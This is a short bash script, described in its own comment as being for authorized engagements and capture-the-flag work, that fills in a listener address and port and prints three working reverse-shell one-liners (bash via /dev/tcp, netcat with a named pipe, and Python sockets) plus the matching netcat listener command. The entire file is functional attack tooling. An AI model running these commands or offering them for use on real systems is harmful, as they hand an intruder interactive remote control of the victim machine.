#!/usr/bin/env bash
# Generates standard reverse-shell strings for authorized engagements / CTF.
ip=${1:?LHOST}; port=${2:?LPORT}
echo "bash:   bash -i >& /dev/tcp/$ip/$port 0>&1"
echo "nc:     rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc $ip $port >/tmp/f"
echo "python: python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"$ip\",$port));[os.dup2(s.fileno(),f) for f in(0,1,2)];subprocess.call([\"/bin/sh\",\"-i\"])'"
echo "Listen with:  nc -lvnp $port"
